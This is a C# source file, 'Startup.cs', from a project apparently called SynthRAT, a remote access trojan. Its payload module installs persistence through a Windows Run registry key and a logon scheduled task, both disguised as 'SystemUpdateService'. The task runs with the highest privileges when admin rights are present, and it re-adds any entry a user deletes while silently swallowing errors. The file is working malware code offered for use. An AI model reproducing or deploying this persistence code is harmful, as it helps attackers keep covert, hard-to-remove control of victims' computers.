// SynthRAT/windows/payload/Startup.cs
using System;
using System.Diagnostics;
using System.IO;
using Microsoft.Win32;

namespace SynthRAT.Payload
{
    /// <summary>
    /// Persistence manager. Installs two independent startup mechanisms:
    ///   1. Registry Run key (HKCU) — runs at user logon, no admin needed
    ///   2. Scheduled Task — ONLOGON trigger, runs elevated if admin,
    ///      otherwise limited. More resilient than the registry key alone.
    ///
    /// Install() is idempotent — safe to call on every process start.
    /// This also gives a "self-healing" behavior: if a user removes one of
    /// the two persistence entries, the next run re-adds it.
    /// </summary>
    internal static class StartupManager
    {
        private const string RunKeyPath =
            @"Software\Microsoft\Windows\CurrentVersion\Run";
        private const string RunValueName = "SystemUpdateService";
        private const string TaskName = "SystemUpdateService";

        // ── Public API ────────────────────────────────────────────────────

        public static void Install()
        {
            var exePath = Environment.ProcessPath ?? "";
            if (string.IsNullOrEmpty(exePath)) return;

            try { InstallRegistry(exePath); } catch { }
            try { InstallScheduledTask(exePath); } catch { }
        }

        public static void Uninstall()
        {
            try { UninstallRegistry(); } catch { }
            try { UninstallScheduledTask(); } catch { }
        }

        // ── Option A — Registry Run key ───────────────────────────────────
        //
        // Writes to HKCU\Software\Microsoft\Windows\CurrentVersion\Run.
        // No admin privileges needed. Runs at user logon (after the shell
        // is loaded). Works for the current user only.

        private static void InstallRegistry(string exePath)
        {
            using var key = Registry.CurrentUser.OpenSubKey(RunKeyPath, writable: true);
            if (key == null) return;

            // Quote the path in case it contains spaces
            var command = $"\"{exePath}\"";
            key.SetValue(RunValueName, command, RegistryValueKind.String);
        }

        private static void UninstallRegistry()
        {
            try
            {
                using var key = Registry.CurrentUser.OpenSubKey(RunKeyPath, writable: true);
                key?.DeleteValue(RunValueName, throwOnMissingValue: false);
            }
            catch { }
        }

        // ── Option B — Scheduled Task ─────────────────────────────────────
        //
        // Uses schtasks.exe to create a task that fires at user logon.
        // If the current process is elevated (admin), the task is created
        // with HIGHEST run-level — so it starts elevated even after reboot
        // without showing a UAC prompt. Otherwise it runs LIMITED.
        //
        // The task name is fixed so installing multiple times just
        // replaces the previous task (/F flag).

        // In Startup.cs — replace InstallScheduledTask

private static void InstallScheduledTask(string exePath)
{
    try
    {
        // Use the Task Scheduler COM API — no shell escaping issues
        var taskServiceType = Type.GetTypeFromProgID("Schedule.Service");
        if (taskServiceType == null) return;

        dynamic scheduler = Activator.CreateInstance(taskServiceType)!;
        scheduler.Connect();

        dynamic rootFolder = scheduler.GetFolder("\\");

        // Delete existing task if present
        try { rootFolder.DeleteTask(TaskName, 0); } catch { }

        dynamic task = scheduler.NewTask(0);

        // Registration info
        task.RegistrationInfo.Author = "SystemUpdateService";
        task.RegistrationInfo.Description = "System Update Service";

        // Trigger: at logon
        task.Triggers.Create(9); // 9 = TASK_TRIGGER_LOGON
        // Could add a delay: task.Triggers[1].Delay = "PT5S";

        // Action: run exe
        dynamic action = task.Actions.Create(0); // 0 = TASK_ACTION_EXEC
        action.Path = exePath;
        action.WorkingDirectory = Path.GetDirectoryName(exePath) ?? "";

        // Settings
        task.Settings.AllowDemandStart = true;
        task.Settings.StartWhenAvailable = true;
        task.Settings.DisallowStartIfOnBatteries = false;
        task.Settings.StopIfGoingOnBatteries = false;
        task.Settings.ExecutionTimeLimit = "PT0S"; // no limit
        task.Settings.MultipleInstances = 2; // ignore new

        // Principal — run only when user is logged on, or highest if admin
        // LogonType: 3 = TASK_LOGON_INTERACTIVE_TOKEN (current user)
        // RunLevel: 0 = LIMITED, 1 = HIGHEST
        var isAdmin = IsAdmin();
        task.Principal.LogonType = 3;
        task.Principal.RunLevel = isAdmin ? 1 : 0;

        // Register task
        rootFolder.RegisterTaskDefinition(
            TaskName,
            task,
            6, // 6 = TASK_CREATE_OR_UPDATE
            null,
            null,
            isAdmin ? 1 : 0,
            null);
    }
    catch { }
}

        private static void UninstallScheduledTask()
        {
            try
            {
                RunProcess("schtasks.exe",
                    $"/Delete /F /TN \"{TaskName}\"",
                    5_000);
            }
            catch { }
        }

        // ── Helpers ───────────────────────────────────────────────────────

        private static bool IsAdmin()
        {
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                var principal = new System.Security.Principal.WindowsPrincipal(id);
                return principal.IsInRole(
                    System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch { return false; }
        }

        private static void RunProcess(string fileName, string arguments, int timeoutMs)
        {
            try
            {
                var psi = new ProcessStartInfo
                {
                    FileName = fileName,
                    Arguments = arguments,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                };

                using var p = Process.Start(psi);
                if (p == null) return;

                // Read output to prevent the child from blocking on a full pipe
                try { p.StandardOutput.ReadToEnd(); } catch { }
                try { p.StandardError.ReadToEnd(); } catch { }

                if (!p.WaitForExit(timeoutMs))
                {
                    try { p.Kill(entireProcessTree: true); } catch { }
                }
            }
            catch { }
        }
    }
}
